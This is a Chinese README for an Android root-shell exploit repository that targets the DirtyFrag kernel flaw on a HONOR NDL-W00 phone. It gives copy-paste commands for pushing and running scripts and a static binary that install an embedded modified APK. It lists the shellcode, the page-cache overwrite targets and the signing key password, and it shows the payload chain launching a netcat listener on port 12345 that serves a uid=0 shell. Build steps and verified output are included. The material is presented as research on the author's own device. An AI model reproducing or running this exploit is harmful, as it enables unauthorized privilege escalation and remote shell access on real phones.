# DirtyFrag-NDL-W00

> **一句话**：荣耀 NDL-W00（Android 14 / MagicOS 8.0）的 DirtyFrag（CVE-2026-43284）root shell PoC。2026-12-26 真机实测通过，拿到 **`uid=0` + 全 CapEff** 的交互 shell。
>
> ⚠️ **不是完整 root**：SELinux 仍为 `Enforcing`，域为 `u:r:shell:s0`，无 `dac_override`；`setenforce 0`、读写 `/data/system`、写 `/data/local/tmp` 均不可用。详见[权限边界](#权限边界)。

---

## 30 秒上手

**只拷一个文件到手机，用 `rish`（Shizuku / Sui）或 `adb shell` 执行即可**。脚本内嵌已签名 APK，会自动解包安装并触发，**无需提前安装任何东西、无需 MT 管理器、无需电脑**。

```sh
# ⭐ 推荐：单文件脚本（rish 不在 $PATH，写完整路径；下方以 ./rish 为例）
adb push device/rish_root.sh /data/local/tmp/rish_root.sh
./rish -c 'sh /data/local/tmp/rish_root.sh'                    # 自动安装+触发+进入 root shell
./rish -c 'sh /data/local/tmp/rish_root.sh "id; getenforce"'   # 执行一条命令后退出
./rish -c 'sh /data/local/tmp/rish_root.sh --status'           # 只看状态，不安装不触发
```

```sh
# 备选：零依赖静态 C++ ELF（无 libc / 无 .so / 无解释器）
adb push device/df-rish /data/local/tmp/df-rish
./rish -c '/data/local/tmp/df-rish'
./rish -c '/data/local/tmp/df-rish "id; getenforce"'
```

```sh
# 电脑端 adb：触发监听后转发端口
./host/root_shell.sh [adb序列号]
printf 'id\n' | ./host/root_shell.sh
```

| 入口 | 文件 | 适合 | 前置 |
| --- | --- | --- | --- |
| **rish 单文件脚本** ⭐ | `device/rish_root.sh` | 手机端最省事；无 TTY 适配 | 仅 Android 内置命令，**零手动前置** |
| **静态 C++ ELF** | `device/df-rish` | 想要纯二进制 | **无依赖**（`readelf -d` 无 `NEEDED`） |
| MT 管理器一键（旧） | `device/mt_root.sh` | 习惯 MT 管理器 | 需先装 `exploit/DirtyFrag-root.apk` |
| 主机 adb | `host/root_shell.sh` | 电脑端操作 | 已触发 12345 监听 |

**运行前提**：屏幕解锁停留桌面、本次开机未触发过（`/dev/df` 是每 boot 一次性 guard）。点击后约 1 秒监听就绪，**本 boot 内可反复连接**；重启后监听消失，重新运行命令即可。

**实测输出**：

```text
uid=0(root) gid=0(root) groups=0(root),3009(readproc) context=u:r:shell:s0
u:r:shell:s0
Uid: 0 0 0 0    Gid: 0 0 0 0    CapEff: 000001ffffffffff
getenforce → Enforcing
```

---

## 设备 / 环境

| 项目 | 实测值 |
| --- | --- |
| 机型 | HONOR NDL-W00（HNNDL-Q，骁龙 680 / SM6225 / bengal，arm64-v8a） |
| 系统 | Android 14 / MagicOS 8.0.0.570(C00E563R101P3)，补丁 2024-12-01，`user` 构建 |
| 内核 | `5.15.149-android13-8-gc3acd08bd6a7`（GKI android13-5.15） |
| SELinux | Enforcing（user 构建 + 策略无 `setenforce` 规则） |
| 其他 | bootloader 锁、AVB/dm-verity 强制、`CONFIG_MODULE_SIG_FORCE=y`、无 `su` |

### 权限边界

| 能力 | 状态 |
| --- | --- |
| `uid=0` + `CapEff=000001ffffffffff` | ✅ |
| TCP 监听、联网、`setprop debug.*`、读 `/proc`、起进程 | ✅ |
| SELinux 关闭 / `setenforce 0` | ❌ 无权限，策略中没有任何 allow 规则 |
| 写 `/data/local/tmp`、读 `/data/system`、`rm /dev/df` | ❌ 域无 capability allow，`dac_override` 被拒 |

> 因此**装不上 KernelSU / Magisk**，也改不了 `/system`；这是该机当前可达的特权上限。

---

## 目录结构

```text
device/
  rish_root.sh         ⭐ 零前置依赖单文件脚本（内嵌 APK，自动解包安装+触发）
  df-rish              ⭐ 零依赖静态 aarch64 ELF（内嵌同一 APK，裸 syscall 实现）
  mt_root.sh           MT 管理器一键脚本（需预装 APK）
  rish-bin/            df-rish 源码与构建脚本
    df-rish.cpp        freestanding C++（无 libc）
    df_apk.S           .incbin 嵌入 APK
    build.sh           一键重建 df-rish
host/root_shell.sh     主机 adb forward 接入（tcp:23456 → 设备 tcp:12345）
exploit/
  DirtyFrag-root.apk   已签名改包（实测版本，脚本内嵌的就是它）
  DirtyFrag-v1.19.apk  上游原始 APK（重建基线）
  libdfroot.so         已写入 v5 payload 的库（与 APK 内一致，sha256 0343338e…）
  payload.S            AArch64 shellcode（v5，265B）
  build.sh             从 v1.19 重建 libdfroot.so + DirtyFrag-root.apk
  signing/pwn.jks      测试签名密钥（别名 pwn / 密码 pwnpass，仅 PoC）
docs/
  NDL-W00_root_诊断报告.md  完整诊断、策略分析与版本迭代记录
  log_evidence.txt          关键 logcat / 实测输出证据
```

---

## 原理速览（可选）

1. **DirtyFrag（CVE-2026-43284）**：AES-CBC ESP 解密直写页缓存（splice/vmsplice），改写只读文件页缓存；入口为改包后的 `df.root` APK。
2. **改写目标**：`crash_dump64 ← splicehelper`、`libbinderdebug.so ← dfroot.ko`、`libc++.so+0xacb20 ← payload.S`，`+0x66d00 ← 16B trampoline` 跳 `basic_ostream::sentry` ctor（`+0x66d04`）。
3. **关键修复**：ctor 被 no-op 后 `__os_` 为空会导致 init SIGSEGV → `AP_S_PANIC`；hook 入口先写 `strb wzr,[x0]; str x1,[x0,#8]` 让调用方安全走失败分支。payload 须 ≤ `0x1c8`（当前 265B）。
4. **交付 shell**：shellcode 在 init 主线程（`gettid()==1`）执行 → `/dev/df` 一次性 guard → `clone(SIGCHLD)` → 写 `/proc/self/attr/exec = u:r:shell:s0` → `execve("/system/bin/sh", ["sh","-c","/system/bin/nc -L -p 12345 /system/bin/sh -i"], NULL)`。`shell ∈ netdomain` 允许监听，每个连接起一个 uid=0 的 `/system/bin/sh -i`。
5. **内嵌 APK 的原因**：核心 `libdfroot.so` 是独立 ELF，需宿主用 `IpSecManager` 建 IPsec UDP 封装 SA，再以 `--encap-port/--sender-port/--spi/--aes-key` 启动；纯 POSIX shell 无法完成这一步，故两种入口均内嵌已验证 APK 并自动安装。

---

## 重建

```sh
# 重建 payload + APK（需 llvm-mc / llvm-objcopy、python3、java、Android build-tools）
cd exploit && ./build.sh [ANDROID_BUILD_TOOLS 目录]
# 已验证重建的 libdfroot.so 与仓库 APK 内一致：sha256 0343338e9ba4fea3…

# 重建零依赖静态 ELF（需支持 aarch64-linux-android 的 clang++，无需 NDK）
./device/rish-bin/build.sh
```

---

## 免责声明

仅供自有设备的安全研究与学习，请勿用于未授权设备。DirtyFrag 漏洞与原始 APK/模块归其原作者所有；本仓库仅包含针对 NDL-W00 的适配 payload、脚本与文档。
